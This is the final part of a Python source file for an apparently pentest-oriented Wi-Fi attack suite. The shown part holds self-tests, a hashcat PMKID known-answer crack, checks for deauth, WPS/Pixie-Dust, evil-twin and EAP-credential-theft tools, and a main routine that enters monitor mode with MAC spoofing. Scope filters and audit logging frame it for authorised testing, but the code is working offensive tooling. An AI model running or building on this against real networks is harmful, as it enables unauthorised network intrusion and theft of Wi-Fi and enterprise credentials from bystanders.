           in_scope({"scope": ["Corp"]}, {"essid": "Corp", "bssid": ""}) and
           not in_scope({"scope": ["Corp"]}, {"essid": "CorpGuest"}) and
           in_scope({"scope": ["Corp-*"]}, {"essid": "Corp-Guest"}) and
           in_scope({"scope": ["AA:BB:CC"]}, {"essid": "x",
                                              "bssid": "AA:BB:CC:00:11:22"}))
    _check("CSV deliverable is formula-injection-safe",
           _csv_cell("=HYPERLINK(1)").startswith("\"'") and
           _csv_cell('a"b') == '"a""b"')
    _check("client fingerprint: randomized MAC + device class",
           mac_is_random("A2:00:00:00:00:00") and
           not mac_is_random("A0:00:00:00:00:00") and
           device_class("A2:00:00:00:00:00").startswith("randomized"))
    _tmp_html = os.path.join(tempfile.mkdtemp(prefix="lancut_html_"), "r.html")
    write_html_report(_tmp_html, {"title": "t"}, [],
                      [{"essid": "<script>x</script>", "bssid": "AA:BB:CC:00:11:22",
                        "security": "WPA2", "clients": 0, "in_scope": True}], [],
                      rf_actions=[{"ts": "t", "action": "deauth",
                                   "bssid": "99:88:77:66:55:44", "channel": "11",
                                   "in_scope": False, "detail": "<img src=x>"}])
    with open(_tmp_html, encoding="utf-8") as _f:
        _html_txt = _f.read()
    shutil.rmtree(os.path.dirname(_tmp_html), ignore_errors=True)
    _check("HTML report escapes injected markup (XSS-safe)",
           "&lt;script&gt;" in _html_txt and "<script>x" not in _html_txt
           and "&lt;img src=x&gt;" in _html_txt and "<img src=x>" not in _html_txt)
    _check("report includes RF chain-of-custody + out-of-scope banner",
           "chain of custody" in _html_txt.lower() and "OUT OF SCOPE" in _html_txt)
    _ec = essid_candidates("Linksys")
    _check("name-derived guesses valid & high-yield",
           bool(_ec) and all(8 <= len(x) <= 63 for x in _ec)
           and len(_ec) == len(set(_ec))
           and "Linksys1" in _ec and "linksys123" in _ec
           and essid_candidates("<hidden>") == [])
    _check("mask keyspace is exact (digits, literals, custom charset)",
           _mask_keyspace(["-a", "3", "?d?d?d?d"]) == 10000
           and _mask_keyspace(["-a", "3", "1" + "?d" * 4]) == 10000
           and _mask_keyspace(["-a", "3", "-1", "?dABCDEF", "?1?1"]) == 256)
    _ks_wl = os.path.join(tempfile.mkdtemp(prefix="lancut_ks_"), "w.txt")
    with open(_ks_wl, "w", encoding="utf-8") as _f:
        _f.write("aaaaaaaa\nbbbbbbbb\ncccccccc\n")
    _check("wordlist keyspace counts lines (× rules when given)",
           _attack_keyspace(["-a", "0", _ks_wl]) == 3)
    shutil.rmtree(os.path.dirname(_ks_wl), ignore_errors=True)
    _check("ETA formatting scales s→m→h→d→y",
           _fmt_eta(30) == "30s" and _fmt_eta(90) == "1m"
           and _fmt_eta(7200).startswith("2h") and _fmt_eta(172800) == "2d"
           and _fmt_eta(86400 * 800).endswith("y"))
    _check("portal theming maps vendor→brand (attack surface, honest footer)",
           _portal_brand("TP-Link")[1] == "TP-Link"
           and _portal_brand("NETGEAR Inc")[1] == "NETGEAR"
           and "Authorized security test." in _portal_page("Net", "", ""))
    _check("handshake quality is honest on a non-capture",
           handshake_quality("/nonexistent/x.cap")[1] is False)
    _check("password→mask shape + learned-mask returns a list",
           _pw_to_mask("Abc123!x") == "?u?l?l?d?d?d?s?l"
           and isinstance(_potfile_masks(), list))
    # Potfile ESSID parse — the Results screen reads the RAW hashcat potfile,
    # whose 22000 line is the CONDENSED form `<digest>*<ESSID_hex>:password`
    # (2 fields), NOT the full `--show` form `WPA*TYPE*HASH*AP*STA*ESSID*…`
    # (field 5). _parse_potline must pull the right ESSID + password from BOTH,
    # or every cracked network shows as "?" and ones sharing a password merge.
    _check("potfile ESSID parse: condensed + full 22000 forms",
           _parse_potline("5a2c*%s:topsecret" % b"MyNet".hex())
           == ("MyNet", "topsecret")
           and _parse_potline("WPA*01*deadbeef*001122334455*667788990011*%s"
                              ":hunter2" % b"HomeAP".hex())
           == ("HomeAP", "hunter2"))
    # bully success-line parse — bully's standalone Pixie result is
    # `[Pixie-Dust] PIN FOUND: 12345670`; the `:` after FOUND must not defeat
    # the PIN regex (or a pixie-recovered PIN is dropped when the key exchange
    # then fails). An attempt/counter line with no keyword or `:` must NOT match.
    _bpin = _WPS_RULES["bully"]["pin"]
    _check("bully PIN parse: FOUND/is/summary hit, attempt line misses",
           _bpin.search("[Pixie-Dust] PIN FOUND: 12345670").group(1) == "12345670"
           and _bpin.search("[*] Pin is '01234567', key is 'x'").group(1)
               == "01234567"
           and _bpin.search("[+] Trying pin 99999999") is None)
    # Deauth is cryptographically futile under PMF (802.11w): the area/auto
    # sweeps must DROP pure WPA3-SAE / OWE targets (pmf=True) but keep crackable
    # WPA2 and WPA2/3-transition (pmf=False). This is the exact filter the
    # sweeps apply, so it proves the skip without a radio.
    _pmf_drop = lambda a: not classify_security(a).get("pmf")
    _check("PMF-protected APs are excluded from deauth sweeps",
           _pmf_drop({"privacy": "WPA2", "auth": "PSK"})
           and _pmf_drop({"privacy": "WPA2 WPA3", "auth": "PSK SAE"})
           and not _pmf_drop({"privacy": "WPA3", "auth": "SAE"})
           and not _pmf_drop({"privacy": "WPA2", "auth": "OWE"}))
    # Scope-pinned capture: when a scope is set, converting a wide capture must
    # DROP out-of-scope AP hashes so nothing outside the ROE is ever cracked.
    _sf_dir = tempfile.mkdtemp(prefix="lancut_scope_")
    _sf = os.path.join(_sf_dir, "w.hc22000")
    with open(_sf, "w", encoding="utf-8") as _f:
        _f.write("WPA*01*h*00deadbeef01*aa*%s***\n" % b"InScope".hex())   # keep
        _f.write("WPA*01*h*00cafef00d02*bb*%s***\n" % b"Neighbour".hex())  # drop
    _sf_res = _scope_filter_hc22000(_sf, {"scope": ["InScope"]})
    with open(_sf, encoding="utf-8") as _f:
        _sf_left = _f.read()
    _sf_none = _scope_filter_hc22000(_sf, {"scope": []})   # no scope → no-op
    shutil.rmtree(_sf_dir, ignore_errors=True)
    _check("scope filter drops out-of-scope AP hashes, keeps in-scope",
           _sf_res == (1, 1) and "InScope".encode().hex() in _sf_left
           and "Neighbour".encode().hex() not in _sf_left and _sf_none is None)
    # RF-transmission audit: every on-air action is recorded with an honest
    # in-scope flag (True in scope, False out of scope) for chain of custody.
    _au_dir = tempfile.mkdtemp(prefix="lancut_audit_")
    rf_audit({"workdir": _au_dir, "scope": ["AABBCC"]}, "deauth",
             "AA:BB:CC:00:11:22", 6, detail="broadcast")   # OUI in scope
    rf_audit({"workdir": _au_dir, "scope": ["AABBCC"]}, "deauth",
             "FF:EE:DD:00:11:22", 6)                         # out of scope
    with open(_rf_audit_file(_au_dir), encoding="utf-8") as _f:
        _au = [json.loads(x) for x in _f if x.strip()]
    shutil.rmtree(_au_dir, ignore_errors=True)
    _check("RF audit logs each TX with an honest in-scope flag",
           len(_au) == 2 and _au[0]["action"] == "deauth"
           and _au[0]["in_scope"] is True and _au[1]["in_scope"] is False)
    # 6 GHz (Wi-Fi 6E) targeting: channel numbers overlap 2.4/5 GHz, so every
    # 6 GHz op tunes by the EXACT centre frequency (channel plan, not a guess) —
    # iw set freq, hcxdumptool '<N>c', airodump '-C <MHz>'. Known-answer the math
    # and the per-tool notation so a 6 GHz attack can never hit the wrong band.
    _check("6 GHz targeting uses exact frequency + correct tool notation",
           channel_freq({"channel": 37, "band": "6ghz"}) == 6135
           and channel_freq({"channel": 1, "band": "6ghz"}) == 5955
           and channel_freq({"channel": "36"}) == 5180          # 5 GHz inferred
           and channel_freq({"channel": "14"}) == 2484          # 2.4 GHz
           and _hcx_channel("37", "6") == "37c"                 # 6 GHz band letter
           and _hcx_channel("6") == "6a"                        # never guess 6 GHz
           and _airodump_lock_args({"channel": "37", "band": "6ghz"})
               == ["-C", "6135"]
           and _airodump_lock_args({"channel": "36"}) == ["-c", "36"])
    # TX-capability gate (5 GHz DFS / regdomain): must be a FAIL-OPEN safety —
    # never block an attack on an UNKNOWN (no phy / unresolved freq), only on a
    # channel the card positively reports it can't transmit on. Here we only
    # assert the safety property (no false block); the real DFS verdict is
    # validated live against the adapter, not in this no-radio check.
    _check("TX gate fails OPEN on unknown (never a false no-TX block)",
           _can_tx_on("nonexistent_iface0", {"channel": "36"}) is True
           and _can_tx_on("nonexistent_iface0",
                          {"channel": "x", "band": "6ghz"}) is True)
    # WPA3 routing: pure SAE (no offline 4-way/PMKID) must be recognised as its
    # own kind so it routes to the ONLINE SAE attack; WPA2/WPA3 transition must
    # classify as crackable so attack_route defers (returns False) to the normal
    # WPA2 4-way capture (the transition downgrade). Assert the classification
    # that drives the route, and that a transition AP doesn't get short-circuited.
    _sae = classify_security({"privacy": "WPA3", "auth": "SAE"})
    _trans = classify_security({"privacy": "WPA2 WPA3", "auth": "PSK SAE"})
    _wep = classify_security({"privacy": "WEP", "auth": ""})
    _check("security routing: WEP / SAE / transition each map to the right kind",
           _sae["kind"] == "wpa3_sae" and _sae["psk_crackable"] is False
           and _trans["kind"] == "transition" and _trans["psk_crackable"] is True
           and _wep["kind"] == "wep" and _wep["psk_crackable"] is True
           and attack_route({"workdir": tempfile.gettempdir()},
                          {"privacy": "WPA2 WPA3", "auth": "PSK SAE",
                           "bssid": "", "channel": "6"}) is False)
    print("    " + (f"{GREEN}{BOLD}all core logic verified{RESET}" if logic_ok
                    else f"{RED}{BOLD}LOGIC FAILURE — see above{RESET}"))

    # ── 1. offline crack: real known-answer test ──
    print(f"\n  {NEON_CYAN}{BOLD}▌ OFFLINE CRACK (known-answer){RESET}")
    essid = "LANCUT_SELFTEST_" + secrets.token_hex(2)
    psk = "sunshine123"
    ap, sta = secrets.token_bytes(6), secrets.token_bytes(6)
    pmk = hashlib.pbkdf2_hmac("sha1", psk.encode(), essid.encode(), 4096, 32)
    pmkid = hmac.new(pmk, b"PMK Name" + ap + sta, hashlib.sha1).digest()[:16]
    line = "WPA*01*{}*{}*{}*{}***".format(
        pmkid.hex(), ap.hex(), sta.hex(), essid.encode().hex())
    wd = tempfile.mkdtemp(prefix="lancut_selftest_")
    hc = os.path.join(wd, "t.hc22000")
    wl = os.path.join(wd, "wl.txt")
    with open(hc, "w") as f:
        f.write(line + "\n")
    with open(wl, "w") as f:
        f.write("\n".join(["password", "12345678", "letmein",
                           psk, "qwerty123"]) + "\n")
    offline_ok = False
    if shutil.which("hashcat") is None:
        warn("hashcat not installed — offline crack test skipped "
             "(install hashcat to enable the GPU pipeline)")
    else:
        info(f"cracking a real PMKID (answer hidden in a {5}-word list) on your "
             f"engine …")
        # the EXACT command the smart pipeline's wordlist stage uses
        try:
            subprocess.run(["hashcat", "-m", "22000", "-w", "3", hc, "-a", "0",
                            wl], timeout=600)
        except subprocess.TimeoutExpired:
            warn("offline crack test timed out (hashcat/GPU wedged?)")
        got = _hc_show(hc)
        rec = got.splitlines()[-1].split(":", 1)[-1] if got else ""
        if rec == psk:
            ok(f"{BOLD}{GREEN}OFFLINE CRACK: PASS{RESET} — recovered the known "
               f"key {NEON_PURPLE}{rec}{RESET} via convert→crack→potfile read")
            offline_ok = True
        else:
            err(f"OFFLINE CRACK: FAIL — expected '{psk}', got "
                f"'{rec or 'nothing'}'")
    # clean up: temp dir + the synthetic potfile entry (leave no trace)
    try:
        pot = os.path.expanduser("~/.local/share/hashcat/hashcat.potfile")
        if os.path.exists(pot):
            tag = essid.encode().hex()
            with open(pot) as f:
                keep = [ln for ln in f if tag not in ln]
            with open(pot, "w") as f:
                f.writelines(keep)
    except OSError:
        pass
    shutil.rmtree(wd, ignore_errors=True)

    # ── 2. online-attack readiness (tools present? injection via Card Check) ──
    print(f"\n  {NEON_CYAN}{BOLD}▌ ONLINE ATTACK READINESS{RESET}")
    checks = [
        ("Deauth", "aireplay-ng", "aircrack-ng"),
        ("PMKID capture", "hcxdumptool", "hcxdumptool"),
        ("WPS scan (wash)", "wash", "reaver"),
        ("WPS attack (reaver)", "reaver", "reaver"),
        ("WPS fallback (bully)", "bully", "bully"),
        ("Pixie-Dust", "pixiewps", "pixiewps"),
        ("mdk4 (strong deauth)", "mdk4", "mdk4"),
        ("Evil-twin AP", "hostapd", "hostapd"),
        ("Evil-twin DHCP/DNS", "dnsmasq", "dnsmasq"),
        ("Enterprise EAP steal", "hostapd-wpe", "hostapd-wpe"),
        ("WPA3-SAE online", "nmcli", "networkmanager"),
    ]
    all_tools = True
    for name, binname, pkg in checks:
        if shutil.which(binname):
            print(f"    {GREEN}✓{RESET} {name:<22} {GHOST}{binname} present{RESET}")
        else:
            all_tools = False
            print(f"    {RED}✗{RESET} {name:<22} {GHOST}install {pkg}{RESET}")
    print(f"    {NEON_YELLOW}▸{RESET} {GHOST}all active attacks also need packet "
          f"injection — confirm with Card Check (4) once your adapter is in.{RESET}")

    # ── 3. offline toolchain ──
    print(f"\n  {NEON_CYAN}{BOLD}▌ OFFLINE TOOLCHAIN{RESET}")
    for name, binname in [("Convert", "hcxpcapngtool"), ("Crack (GPU)", "hashcat"),
                          ("Crack (CPU)", "aircrack-ng")]:
        mark = f"{GREEN}✓{RESET}" if shutil.which(binname) else f"{RED}✗{RESET}"
        print(f"    {mark} {name:<22} {GHOST}{binname}{RESET}")

    # ── verdict ──
    print(f"\n  {NEON_PINK}▌{RESET} {BOLD}VERDICT{RESET}")
    print("    core logic             : "
          + (f"{GREEN}ALL VERIFIED{RESET}" if logic_ok
             else f"{RED}FAILURE — see above{RESET}"))
    print("    offline crack pipeline : "
          + (f"{GREEN}PROVEN{RESET}" if offline_ok else f"{NEON_YELLOW}not run{RESET}"))
    print("    online attack tools    : "
          + (f"{GREEN}all installed{RESET}" if all_tools
             else f"{NEON_YELLOW}some missing (see above){RESET}"))
    print(f"    online injection       : {GHOST}confirm with an injection-capable "
          f"USB adapter (Card Advisor: i){RESET}")
    print()
    ask("press Enter", default="")


def _safe_workdir(ans, default):
    """Resolve the output-directory answer, guarding against a stray single-key
    mis-answer (y/n/e/yes/no) becoming the scan folder — that's how scans once
    landed in a junk '…/n' dir. Such answers fall back to the suite default."""
    a = (ans or "").strip()
    if a.lower() in ("", "y", "n", "e", "yes", "no", "q"):
        return os.path.abspath(default)
    return os.path.abspath(os.path.expanduser(a))


def main():
    _mouse_off()                 # clear any mouse mode a prior crashed run left on
    if "--selftest" in sys.argv[1:]:
        cfg = load_settings()
        set_theme(cfg["theme"])
        do_selftest()
        return
    force_offline = any(a in ("--offline", "-o") for a in sys.argv[1:])
    cfg = load_settings()
    set_theme(cfg["theme"])
    banner(animate=cfg["animate"])

    platform = detect_platform()
    if platform != "linux":
        info(f"platform detected: {BOLD}{platform}{RESET}")

    default_dir = cfg.get("workdir") or WORKDIR_DEFAULT
    rf = (not force_offline) and _rf_capable()

    if not rf:
        # ── OFFLINE MODE (phone / Termux / no adapter / no root) ──
        warn("OFFLINE mode — " + "; ".join(_offline_reasons(force_offline)))
        info("available here: wordlist forge, crack, convert, verify, results, "
             "report, wordlists, scope. RF capture/attacks are disabled.")
        if platform in ("android", "termux"):
            info("RF attacks on a phone need Kali NetHunter (root + custom "
                 "kernel) and an external monitor-mode USB-C Wi-Fi adapter.")
        workdir = _safe_workdir(ask("output/working directory",
                                    default=default_dir), default_dir)
        os.makedirs(workdir, exist_ok=True)
        state = {
            "iface": None, "offline": True,
            "aps": [], "stations": [], "injection": None,
            "tools": detect_tools(), "gpu": detect_gpu(),
            **cfg, "workdir": workdir,
        }
        set_theme(state["theme"])
        probe_capabilities(state)          # offline: all-False caps map
        _load_scan(state)                  # offer to reload the last saved map
        absorb_disk_aps(state)             # + fold in every past BSSID on disk
        _auto_resume_sessions(state)       # resume/surface interrupted cracks
        ask("press Enter to open the panel", default="")
        panel_loop(state)
        return

    # ── FULL RF MODE ──
    preflight()
    workdir = _safe_workdir(ask("capture/output directory",
                                default=default_dir), default_dir)
    os.makedirs(workdir, exist_ok=True)
    iface = select_interface()

    # Enter monitor mode explicitly (instead of `with`) so the active adapter can
    # be hot-swapped at runtime (Switch adapter, key f) — the live MonitorMode is
    # kept in state["_mon"], and the finally always restores whatever is active
    # now, switched or not. With no switch this is byte-identical to the old
    # `with MonitorMode(...)`.
    mon = MonitorMode(iface, random_mac=cfg.get("random_mac", False),
                      mac_vendor=cfg.get("mac_vendor", True),
                      tx_stealth=cfg.get("tx_stealth", False))
    # __enter__ and the state build live INSIDE the try so the finally restores
    # the card even if either one fails — no window where the adapter is left in
    # monitor mode with a spoofed MAC because startup raised. __exit__ is
    # idempotent and safe to call after a partial enter (see MonitorMode).
    state = {}
    try:
        mon.__enter__()
        state = {
            "iface": mon.iface, "offline": False,
            "aps": [], "stations": [], "injection": None,
            "tools": detect_tools(), "gpu": detect_gpu(),
            "_mon": mon,
            **cfg, "workdir": workdir,
        }
        set_theme(state["theme"])
        # Quick sanity check at launch (full all-channel sweep lives in the
        # Card Check action, so startup never hangs on a dead-injection card).
        state["injection"] = injection_test(mon.iface, retries=0,
                                            channels=["1", "6", "11"])
        # Auto-configure the best working setup for THIS adapter (real caps).
        auto_tune(state)
        _disable_all_power_save()          # auto: power-save OFF on every radio
        _load_scan(state)                  # offer to reload the last saved map
        absorb_disk_aps(state)             # + fold in every past BSSID on disk
        _auto_resume_sessions(state)       # resume/surface interrupted cracks
        ask("press Enter to open the panel", default="")
        panel_loop(state)
    finally:
        active = state.get("_mon") or mon
        if active:
            active.__exit__(None, None, None)


if __name__ == "__main__":
    # Ensure Ctrl-C unwinds the `with` block so the card is always restored.
    signal.signal(signal.SIGINT, signal.default_int_handler)
    try:
        main()
    except KeyboardInterrupt:
        print()
        warn("interrupted")
    except Exception as exc:  # noqa: BLE001
        err(str(exc))
        sys.exit(1)
